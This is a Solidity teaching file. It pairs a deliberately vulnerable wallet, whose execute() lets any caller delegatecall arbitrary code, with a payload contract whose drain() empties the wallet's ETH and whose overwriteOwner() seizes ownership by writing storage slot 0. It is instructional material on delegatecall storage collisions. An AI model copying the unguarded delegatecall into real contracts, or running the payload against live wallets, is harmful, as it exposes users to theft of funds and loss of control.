// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @notice Intentionally vulnerable teaching contract.
/// Any caller can choose arbitrary code to execute in this wallet's context.
contract UnsafeDelegatecallWallet {
    // Keep this as the first storage variable: the payload's overwriteOwner()
    // deliberately demonstrates a storage-slot collision at slot 0.
    address public owner;

    event DelegatecallExecuted(address indexed implementation, bytes data);

    constructor(address owner_) payable {
        require(owner_ != address(0), "zero owner");
        owner = owner_;
    }

    receive() external payable {}

    function execute(address implementation, bytes calldata data)
        external
        returns (bytes memory result)
    {
        require(implementation.code.length > 0, "implementation has no code");

        (bool ok, bytes memory returnedData) = implementation.delegatecall(data);
        require(ok, "delegatecall failed");

        emit DelegatecallExecuted(implementation, data);
        return returnedData;
    }
}

/// @notice Demonstration payload. With delegatecall, address(this) is the wallet,
/// so its ETH balance and storage are accessed in the wallet's context.
contract DelegatecallPayload {
    function drain(address payable recipient) external {
        require(recipient != address(0), "zero recipient");

        uint256 amount = address(this).balance;
        require(amount > 0, "wallet is empty");

        (bool ok, ) = recipient.call{value: amount}("");
        require(ok, "transfer failed");
    }

    /// @dev The wallet's owner is stored in slot 0. This intentionally overwrites it.
    function overwriteOwner(address newOwner) external {
        require(newOwner != address(0), "zero owner");
        assembly {
            sstore(0, newOwner)
        }
    }
}
